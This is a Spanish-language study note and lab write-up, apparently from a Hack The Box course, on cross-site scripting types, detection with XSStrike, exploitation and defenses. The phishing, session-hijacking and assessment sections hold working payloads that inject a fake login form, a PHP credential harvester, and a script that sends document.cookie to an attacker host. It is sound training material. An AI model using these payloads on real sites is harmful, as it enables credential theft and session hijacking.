---
tags:
  - xss
  - javascript
  - seguridad-web
  - ciberseguridad
  - ctf
aliases:
  - XSS
  - Cross-Site Scripting
  - Phishing XSS
  - Session Hijacking XSS
---

# Cross-Site Scripting (XSS)

> [!abstract] Resumen
> El **Cross-Site Scripting (XSS)** es una vulnerabilidad que permite a un atacante inyectar código JavaScript en una página web, el cual se ejecuta en el navegador de la víctima al visitarla, aprovechando una falla en la sanitización de las entradas del usuario. Esta nota cubre los tres tipos de XSS (almacenado, reflejado y basado en DOM), cómo descubrirlos, escenarios de explotación práctica (defacing, phishing, session hijacking) y las defensas recomendadas.

## Índice

- [[#Conceptos Clave]]
- [[#XSS Almacenado]]
- [[#XSS Reflejado]]
- [[#DOM XSS]]
- [[#Descubrir XSS]]
- [[#Defacing]]
- [[#Phishing]]
- [[#Session Hijacking]]
- [[#Prevención XSS]]
- [[#Skill Assessment]]

---

## Conceptos Clave

- **Cross-Site Scripting (XSS):** vulnerabilidad que permite a un atacante inyectar código JavaScript en una página web. Este código se ejecuta en el navegador de la víctima cuando visita la página, aprovechando una falla en la sanitización de las entradas del usuario.
- **Ejecución en el lado del cliente:** los ataques XSS solo afectan al usuario que visita la página (el cliente), no directamente al servidor. Aunque el impacto directo en el servidor es bajo, su alta probabilidad de ocurrencia lo convierte en un riesgo medio.
- **Tipos de XSS:**
    - **Almacenado (Stored/Persistent):** el código malicioso se guarda en el servidor (por ejemplo, en un comentario o una publicación) y afecta a todos los usuarios que ven ese contenido. Es el tipo más crítico.
    - **Reflejado (Reflected/Non-Persistent):** el código se envía a través de una petición (por ejemplo, un parámetro de búsqueda en una URL) y el servidor lo "refleja" en la respuesta, ejecutándose solo para el usuario que hizo clic en el enlace malicioso.
    - **Basado en DOM:** el ataque ocurre enteramente en el navegador del cliente, sin que la entrada maliciosa llegue al servidor. El script manipula la estructura de la página (el DOM) directamente.

Con un ataque XSS, un atacante puede robar las cookies de sesión de un usuario para suplantar su identidad, forzar al navegador a realizar acciones maliciosas (como cambiar la contraseña) o redirigir al usuario a sitios fraudulentos.

Las vulnerabilidades XSS son extremadamente comunes y han afectado a grandes plataformas como MySpace (Samy Worm), Twitter y Google, lo que demuestra que deben tomarse muy en serio.

---

## XSS Almacenado

Este tipo de vulnerabilidad es crítico, ya que, como su nombre indica, el payload queda almacenado dentro de la página; es decir, cualquier persona que visite el sitio podrá verlo y verse afectada por él. Por ello es importante sanitizar las entradas del lado del cliente, y esta amenaza solo se puede eliminar desde la base de datos del backend. La forma de detectar que el ataque funcionó es inyectar el payload en la página y, al recargarla, comprobar que se recupera; si al visitar la página nuevamente sigue apareciendo, significa que funcionó, y así se mostrará tanto a nosotros como a cualquiera que visite el sitio.

#### To get the flag, use the same payload we used above, but change its JavaScript code to show the cookie instead of showing the url.

Basta con buscar cómo se mostraría una cookie en JS y cambiarla en el script, quedando de la siguiente manera:

**Payload:**

```html
<script>alert(document.cookie)</script>
```

Esto hace que salte una alerta en la que veremos la flag.

---

## XSS Reflejado

Este otro tipo de vulnerabilidad es similar, con la única diferencia de que el cambio que hemos hecho no se mantiene al recargar la página; es decir, si cambiamos de página no seguirá estando el payload que cargamos, y si queremos hacer llegar este ataque a alguien en específico es necesario copiar la URL donde fue cargado el payload y pasársela a nuestro objetivo para que pueda cumplir su función.

#### To get the flag, use the same payload we used above, but change its JavaScript code to show the cookie instead of showing the url.

Basta con cambiar el valor que debería mostrar la alerta por el valor que muestra la cookie:

**Payload:**

```html
<script>alert(document.cookie)</script>
```

Esto hace que salga una alerta que contendrá la cookie que nos piden.

---

## DOM XSS

- **DOM-based XSS:** tipo de XSS no persistente (o reflejado) donde el payload se procesa completamente en el lado del cliente mediante JavaScript. La entrada del usuario modifica el Document Object Model (DOM) directamente en el navegador sin ser enviada al servidor.
- **Source y Sink (fuente y sumidero):** un `Source` es un objeto de JavaScript que acepta la entrada del usuario (como un parámetro de la URL). Un `Sink` es una función que escribe esta entrada en la página (como `innerHTML` o `document.write()`). La vulnerabilidad existe cuando un `Sink` inseguro escribe datos no sanitizados provenientes de un `Source`.

Se puede identificar un posible DOM XSS al observar parámetros en la URL que usan una almohadilla (`#`), ya que estos son manejados por el navegador y no se envían al servidor. Si al enviar un formulario no se genera una solicitud de red en las herramientas de desarrollador del navegador, es un fuerte indicador de que el procesamiento se está realizando en el lado del cliente.

> [!note] Ten cuidado con
> Algunas funciones `Sink`, como `innerHTML`, tienen características de seguridad incorporadas que bloquean las etiquetas `<script>`. En estos casos, se deben usar payloads alternativos, como los manejadores de eventos de HTML (`onerror`, `onload`), para ejecutar el código JavaScript. Por ejemplo: `<img src="" onerror=alert(1)>`.

#### To get the flag, use the same payload we used above, but change its JavaScript code to show the cookie instead of showing the url.

Usar el payload que nos dan, poniéndole el valor para que podamos ver la cookie sin usar la etiqueta `script` dentro del payload:

**Payload:**

```html
<img src="" onerror=alert(document.cookie)>
```

Y esto nos dará la flag.

---

## Descubrir XSS

- **Descubrimiento automatizado:** herramientas como Nessus, Burp Pro o XSStrike para escanear una aplicación web. Estas herramientas envían automáticamente una variedad de payloads de XSS a los campos de entrada y analizan la respuesta para detectar si el código se ha inyectado correctamente.
- **Descubrimiento manual:** un analista prueba manualmente diferentes payloads de XSS, a menudo copiados de listas extensas como las de PayloadAllTheThings. Este método puede ser ineficiente debido a la gran cantidad de payloads que existen para diferentes contextos.
- **Revisión de código:** es el método más fiable para detectar vulnerabilidades XSS. Consiste en analizar el código fuente (tanto del lado del servidor como del cliente) para entender cómo se manejan las entradas del usuario y dónde podrían ser vulnerables a una inyección.

Un pentester puede usar una herramienta como `XSStrike` para realizar un escaneo inicial en una URL con parámetros. Si la herramienta indica una posible vulnerabilidad, el siguiente paso es verificarla manualmente intentando ejecutar un payload simple como `<script>alert(1)</script>`.

Puntos a considerar:

- Las herramientas automatizadas no siempre son precisas y sus hallazgos deben ser verificados manualmente.
- Los payloads de XSS no solo se pueden inyectar en campos de formulario; también pueden introducirse en cabeceras HTTP como `User-Agent` o `Cookie` si sus valores se muestran en la página.
- Muchos payloads de listas públicas no funcionarán en todos los casos, ya que están diseñados para evadir filtros específicos o para funcionar en contextos de inyección muy particulares.

#### Utilize some of the techniques mentioned in this section to identify the vulnerable input parameter found in the above server. What is the name of the vulnerable parameter?

Basta con usar la herramienta que nos proporcionaron y mandar datos ficticios en el formulario; así obtenemos los parámetros de la URL.

**Comando:**

```bash
python xsstrike.py -u 'http://154.57.164.74:36386/?fullname=fvfvf&username=admin+&password=admin&email=kfkkv%40gmail.com'
```

**Salida:**

```
XSStrike v3.1.5

[~] Checking for DOM vulnerabilities
[+] WAF Status: Offline
[!] Testing parameter: fullname
[-] No reflection found
[!] Testing parameter: username
[-] No reflection found
[!] Testing parameter: password
[-] No reflection found
...
```

Leyendo toda la salida nos damos cuenta de cuál es el parámetro con la vulnerabilidad.

#### What type of XSS was found on the above server? "name only"

**Reflected**

Es Reflected porque el payload solo se refleja en la respuesta de la petición puntual que hace XSStrike; no queda guardado en el servidor ni afecta a otros usuarios al visitar la página más tarde, a diferencia de un XSS Almacenado.

---

## Defacing

- **Defacing (desfiguración):** acto de alterar la apariencia visual de un sitio web para todos sus visitantes. A menudo se realiza para anunciar públicamente que un sitio ha sido comprometido. Este tipo de ataque puede tener un impacto significativo en la reputación y las finanzas de una empresa.
- **Elementos de desfiguración:** se logra mediante la inyección de código JavaScript (a través de XSS) que modifica propiedades clave del DOM. Los elementos más comunes que se manipulan son:
    - `document.body.style.background` o `document.body.background`: para cambiar el color o la imagen de fondo.
    - `document.title`: para cambiar el título que aparece en la pestaña del navegador.
    - `element.innerHTML`: para reemplazar completamente el contenido de un elemento HTML, como el `<body>` entero, y mostrar un mensaje personalizado.

Un atacante explota una vulnerabilidad de XSS Almacenado para inyectar uno o más scripts. Por ejemplo, un script puede establecer un fondo negro, otro puede cambiar el título a "Hackeado", y un tercero puede usar `innerHTML` para borrar el contenido original de la página y reemplazarlo con un mensaje y un logo del atacante. El resultado es que cualquier usuario que visite la página verá la versión desfigurada.

---

## Phishing

#### Try to find a working XSS payload for the Image URL form found at '/phishing' in the above server, and then use what you learned in this section to prepare a malicious URL that injects a malicious login form. Then visit '/phishing/send.php' to send the URL to the victim, and they will log into the malicious login form. If you did everything correctly, you should receive the victim's login credentials, which you can use to login to '/phishing/login.php' and obtain the flag.

Primero visitamos el sitio y nos damos cuenta de que lo único que hay es una casilla para subir una URL de imagen. Usando las herramientas, ponemos algo dentro de la casilla, como una palabra de prueba; teniendo esto en cuenta, podemos usar XSStrike.

**Comando:**

```bash
python xsstrike.py -u 'http://10.129.234.166/phishing/index.php?url=test'
```

**Salida:**

```
XSStrike v3.1.5

[~] Checking for DOM vulnerabilities
[+] WAF Status: Offline
[!] Testing parameter: url
[!] Reflections found: 1
[~] Analysing reflections
[~] Generating payloads
[!] Payloads generated: 3096
------------------------------------------------------------
[+] Payload: '><detAiLS%0aoNPoINteRentEr+=+a=prompt,a()//
[!] Efficiency: 100
[!] Confidence: 9
```

Por los resultados nos damos cuenta de que la URL tiene una vulnerabilidad en el parámetro `url`, y podemos ver el tipo de payload que acepta, así que lo adaptamos para confirmar que funciona.

**Payload:**

```html
'><img src=x onerror=alert(document.cookie)>
```

Esta carga debería mostrar la cookie de nuestra sesión. Al probarlo:

![[test.png]]

Efectivamente funciona, y en base a esto podemos desarrollar un login falso e inyectarlo en el sitio.

**Payload:**

```html
'><script>document.write('<h3>Please login to continue</h3><form action=http://OURIP/><input type="text" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');</script>
```

Probamos el payload para verificar que el login se inyecta correctamente:

![[login.png]]

Vemos que se hizo una inyección correcta; sin embargo, aún quedan visibles tanto la casilla para poner una URL de imagen como una cadena debajo de nuestros campos, así que debemos limpiar esto para que funcione y tenga más credibilidad. El payload modificado queda de la siguiente manera:

**Payload:**

```html
'><script>document.write('<h3>Please login to continue</h3><form action=http://OURIP/><input type="text" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();</script><!--
```

![[clean_loggin.png]]

Ahora se ve más creíble nuestro login, pero falta algo: lo que ponga el usuario no se almacenará en ningún lugar, por lo que al momento de iniciar sesión saltará el error "No se puede acceder a este sitio", lo cual también restaría credibilidad. Por ello hay que montar un servidor en nuestro dispositivo; probemos primero con uno básico de netcat.

Comenzamos habilitando el oyente de netcat:

**Comando:**

```bash
sudo nc -lvnp 80
```

**Salida:**

```
[sudo] contraseña para eyeslight:
Listening on 0.0.0.0 80
```

Probamos en el sitio metiendo datos de prueba:

![[test2.png]]

Al darle al botón de login tenemos la siguiente salida:

```
Connection received on OURIP
GET /?username=test&password=test&submit=Login HTTP/1.1
Host: OURIP
...
```

Podemos ver que efectivamente nos llegan los valores puestos en los campos, pero no se nos redirige a ningún lado, y esto nuevamente resta credibilidad. Lo ideal es que, tras enviar el formulario, se nos muestre de nuevo la casilla para poner la URL de la imagen.

Para esto haremos un script en PHP que resuelva este problema.

**Script:**

```php
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
    header("Location: http://SERVER_IP/phishing/index.php");
    fclose($file);
    exit();
}
?>
```

A este script le pondremos la IP de nuestro laboratorio, lo nombraremos `index.php` y lo guardaremos en la ruta `/tmp/tmpserver/`. Ya estando ahí, ejecutamos el siguiente comando:

**Comando:**

```bash
sudo php -S 0.0.0.0:80
```

Si lo hicimos correctamente, debería mostrarnos la página de esta forma:

![[success.png]]

Y en nuestra terminal veremos esto:

**Comando y salida:**

```bash
sudo php -S 0.0.0.0:80
[Mon Dec 14 20:57:40 2026] PHP 8.5.13 Development Server (http://0.0.0.0:80) started
[Mon Dec 14 20:57:43 2026] OURIP:39470 Accepted
[Mon Dec 14 20:57:43 2026] OURIP:39470 [302]: GET /?username=test&password=test&submit=Login
[Mon Dec 14 20:57:43 2026] OUR-IP:39470 Closing
```

Con los datos de prueba funcionando, copiamos la URL que usamos con el script.

**URL:**

```
http://10.129.26.85/phishing/index.php?url=%27%3E%3Cscript%3Edocument.write%28%27%3Ch3%3EPlease+login+to+continue%3C%2Fh3%3E%3Cform+action%3Dhttp%3A%2F%2F"OURIP"%3A%2F%3E%3Cinput+type%3D%22text%22+name%3D%22username%22+placeholder%3D%22Username%22%3E%3Cinput+type%3D%22password%22+name%3D%22password%22+placeholder%3D%22Password%22%3E%3Cinput+type%3D%22submit%22+name%3D%22submit%22+value%3D%22Login%22%3E%3C%2Fform%3E%27%29%3Bdocument.getElementById%28%27urlform%27%29.remove%28%29%3B%3C%2Fscript%3E%3C%21--
```

Nos dirigimos a la ruta indicada, `/phishing/send.php`, y pegamos la URL que copiamos:

![[url.png]]

Se valida la solicitud, y en nuestra consola obtenemos lo siguiente:

```
[Mon Dec 14 21:06:31 2026] OURIP:56054 Closing
[Mon Dec 14 21:07:44 2026] 10.129.26.85:37826 Accepted
[Mon Dec 14 21:07:44 2026] 10.129.26.85:37826 [302]: GET /?username=admin&password=p1zd0nt57341myp455&submit=Login
[Mon Dec 14 21:07:44 2026] 10.129.26.85:37826 Closing
```

Obtenemos la contraseña y el nombre de usuario, así que nos dirigimos a la otra ruta indicada y ponemos los valores que obtuvimos:

![[credentials.png]]

Esto nos lleva a otra ventana y...

![[flag.png]]

---

## Session Hijacking

#### Try to repeat what you learned in this section to identify the vulnerable input field and find a working XSS payload, and then use the 'Session Hijacking' scripts to grab the Admin's cookie and use it in 'login.php' to get the flag.

Primero, para resolver este ejercicio, es importante saber que nuestras entradas no nos llegan a nosotros sino a un administrador en su panel de control. Por ello es muy importante usar un script remoto que haga que las peticiones pasen por nuestro dispositivo, probando varios scripts hasta dar con uno que funcione.

**Payload que funcionó:**

```html
"><script src=http://OUR_IP/field></script>
```

> [!note]
> En 2 campos no es necesario poner este script, ya que el campo contraseña se hashea y el campo email solo acepta terminaciones válidas.

Probamos los scripts correspondientes a cada campo; si no sabemos qué nombre lleva cada campo, podemos usar las herramientas de desarrollador para inspeccionar y verlo.

![[payload.png]]

Encendemos nuestro servidor PHP y luego le damos a "Register". Vemos que en la página aparece el aviso "Thank you for registering. An Admin will review your registration request." Revisamos nuestra consola:

**Comando y salida:**

```bash
sudo php -S 0.0.0.0:80
[sudo] contraseña para eyeslight:
[Tue Dec 15 11:12:19 2026] PHP 8.5.13 Development Server (http://0.0.0.0:80) started
[Tue Dec 15 11:13:00 2026] 10.129.26.181:59512 Accepted
[Tue Dec 15 11:13:00 2026] 10.129.26.181:59512 [404]: GET /imgurl - No such file or directory
[Tue Dec 15 11:13:00 2026] 10.129.26.181:59512 Closing
```

> [!note]
> Esto se hizo en la ruta `/tmp/tmpserver`, que es la que se recomendaba en la sesión.

Con el aviso que nos da podemos ver cuál es el campo vulnerable. Dicho esto, ya sabemos qué campo atacar y confirmamos que es vulnerable a un XSS. Ahora podemos hacer un script que nos devuelva la cookie de sesión y cargarlo en el campo para que se ejecute de manera remota.

**Script:**

```javascript
new Image().src='http://OUR-IP/index.php?c='+document.cookie
```

Creamos el archivo con ese contenido, y ahora, en nuestro payload, en el apartado de URL, en vez de `imgurl` va el nombre del archivo que creamos. Queda de la siguiente manera:

**Payload:**

```html
"><script src=http://OUR-IP/script.jd></script>
```

![[script_remote.png]]

Vemos del lado de la consola, al darle a "Register":

```
[Tue Dec 15 11:23:53 2026] 10.129.26.181:59666 Closing
[Tue Dec 15 11:24:08 2026] 10.129.26.181:59696 Accepted
[Tue Dec 15 11:24:08 2026] 10.129.26.181:59696 [200]: GET /script.js
[Tue Dec 15 11:24:08 2026] 10.129.26.181:59696 Closing
[Tue Dec 15 11:24:09 2026] 10.129.26.181:59698 Accepted
[Tue Dec 15 11:24:09 2026] 10.129.26.181:59698 [404]: GET /index.php?c=cookie=cookie - No such file or directory
[Tue Dec 15 11:24:09 2026] 10.129.26.181:59698 Closing
```

Nos entrega la cookie de sesión, pero si nos llegaran demasiadas cookies al mismo tiempo, probablemente se mezclarían entre sí. Por ello, lo ideal es hacer un script que genere un documento donde se ordene cada cookie recibida.

Creamos el siguiente script y lo nombramos `index.php`:

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

Ejecutamos nuevamente nuestro payload:

```
[Tue Dec 15 11:30:24 2026] 10.129.26.181:59794 Accepted
[Tue Dec 15 11:30:24 2026] 10.129.26.181:59794 [200]: GET /script.js
[Tue Dec 15 11:30:24 2026] 10.129.26.181:59794 Closing
[Tue Dec 15 11:30:25 2026] 10.129.26.181:59798 Accepted
[Tue Dec 15 11:30:25 2026] 10.129.26.181:59798 [200]: GET /index.php?c=cookie=cookie
[Tue Dec 15 11:30:25 2026] 10.129.26.181:59798 Closing
```

No aparece ningún error, así que revisamos el archivo que genera el script PHP:

**Comando:**

```bash
cat cookies.txt
```

**Salida:**

```
Victim IP: 10.129.26.181 | Cookie: cookie=cookie
```

Lo vemos registrado de forma ordenada.

Ahora bien, nos indican que vayamos a la ruta `login.php`, y vemos que es un login común y corriente:

![[login 1.png]]

Sin embargo, ya tenemos el valor y el nombre de la cookie, así que podemos editarlos usando las herramientas de desarrollador. Nos dirigimos al apartado de almacenamiento (Storage) y le damos a agregar en el icono de la izquierda.

![[dev-tools.png]]

Solo cambiamos los valores mencionados por los que obtuvimos y recargamos la página; esto nos inicia sesión y obtenemos la flag.

![[flagg.png]]

---

## Prevención XSS

Esta sección explica cómo defender una aplicación web contra vulnerabilidades de Cross-Site Scripting (XSS). La defensa se centra en dos puntos clave: el **`Source`** (origen), donde la aplicación recibe datos del usuario, y el **`Sink`** (destino), donde esos datos se muestran. La protección debe implementarse tanto en el front-end como en el back-end.

### Defensas en el front-end (lado del cliente)

Las medidas en el front-end son una primera capa de defensa, aunque no deben ser la única.

1. **Validación de entradas:** se utiliza JavaScript para asegurar que los datos del usuario cumplan con un formato esperado antes de ser enviados. Por ejemplo, verificar que un campo de correo electrónico contenga una dirección con un formato válido usando expresiones regulares (Regex).
2. **Sanitización de entradas:** consiste en limpiar la entrada del usuario para eliminar o escapar caracteres que podrían usarse para inyectar código. Se recomienda usar librerías como **DOMPurify** para eliminar código HTML o JavaScript malicioso.
3. **Evitar funciones peligrosas:** es crucial no usar funciones que insertan HTML crudo directamente en el DOM a partir de datos del usuario. Algunas de estas funciones son `innerHTML`, `document.write()` y, en jQuery, `.html()`. Usarlas con datos no sanitizados es una causa común de DOM XSS.

### Defensas en el back-end (lado del servidor)

Las defensas en el back-end son fundamentales, ya que las protecciones del front-end pueden ser fácilmente eludidas por un atacante.

1. **Validación y sanitización de entradas:** al igual que en el front-end, el servidor debe validar que los datos recibidos sean del tipo y formato correctos. También debe sanitizarlos para escapar caracteres especiales, usando funciones como `addslashes` en PHP o librerías como DOMPurify en NodeJS. **Nunca se debe confiar en los datos que llegan del cliente.**
2. **Codificación de salida (output encoding):** una de las defensas más efectivas. Antes de mostrar cualquier dato proveniente del usuario en una página HTML, los caracteres especiales deben ser codificados a sus entidades HTML correspondientes (por ejemplo, `<` se convierte en `&lt;`). Esto hace que el navegador los muestre como texto en lugar de interpretarlos como código. En PHP se usan funciones como `htmlspecialchars()` o `htmlentities()`.
3. **Configuración segura del servidor:**
    - **Content Security Policy (CSP):** encabezado HTTP que permite definir desde dónde se pueden cargar recursos como scripts, restringiendo la ejecución de código no autorizado.
    - **Banderas de cookies `HttpOnly` y `Secure`:** la bandera `HttpOnly` impide que JavaScript acceda a las cookies, mitigando el robo de sesiones. `Secure` asegura que las cookies solo se envíen a través de HTTPS.
    - **Web Application Firewall (WAF):** puede detectar y bloquear peticiones que contengan payloads de XSS antes de que lleguen a la aplicación.

En resumen, una defensa robusta contra XSS requiere un enfoque en capas, combinando validación, sanitización y codificación tanto en el cliente como en el servidor, complementado con configuraciones de seguridad a nivel de servidor.

---

## Skill Assessment

#### What is the value of the 'flag' cookie?

Primero visitamos la página:

![[psge.png]]

Vemos que tenemos un campo de búsqueda que reflejaba lo buscado en la URL. Pensé en hacerle fuzzing, pero tras varios intentos el fuzzer no encontró nada, así que lo descarté. Sin embargo, había un apartado de comentarios:

![[comment.png]]

Al enviar datos, estos no se mostraban en la página, por lo que deben llegar a otra parte del lado del administrador. Probando payloads y con nuestro servidor PHP encendido, obtenemos esto:

**Payload que funcionó:**

```html
<script src=http://OUR_IP/url></script>
```

Al poner este payload en los campos Name y email, nos arrojaba un error de validación, por lo que deducimos que a esos campos no se les puede aplicar el payload. Continuando con lo demás, nos damos cuenta de algo:

![[script_try.png]]

De nuestro lado, en la terminal aparece lo siguiente:

```
[Tue Dec 15 13:16:52 2026] 10.129.26.115:44026 Accepted
[Tue Dec 15 13:16:52 2026] 10.129.26.115:44026 [200]: GET /url
[Tue Dec 15 13:16:52 2026] 10.129.26.115:44026 Closing
```

Con esto confirmamos que el campo `url` es vulnerable a un XSS.

Teniendo esto en cuenta, podemos usar el script de los ejercicios anteriores para obtener la cookie, cambiando la ruta por el nombre del script, de la siguiente manera:

![[load_script.png]]

Veamos lo que se refleja en nuestra terminal:

```
[Tue Dec 15 13:20:13 2026] 10.129.26.115:44104 Accepted
[Tue Dec 15 13:20:13 2026] 10.129.26.115:44104 [200]: GET /script.js
[Tue Dec 15 13:20:13 2026] 10.129.26.115:44104 Closing
[Tue Dec 15 13:20:13 2026] 10.129.26.115:44106 Accepted
[Tue Dec 15 13:20:13 2026] 10.129.26.115:44106 [200]: GET /index.php?c=wordpress_test_cookie=WP%20Cookie%20check;%20wp-settings-time-2=1797362412;%20flag=HTB{flag!}
[Tue Dec 15 13:20:13 2026] 10.129.26.115:44106 Closing
```

La flag queda expuesta en la cookie capturada: `HTB{flag!}`.
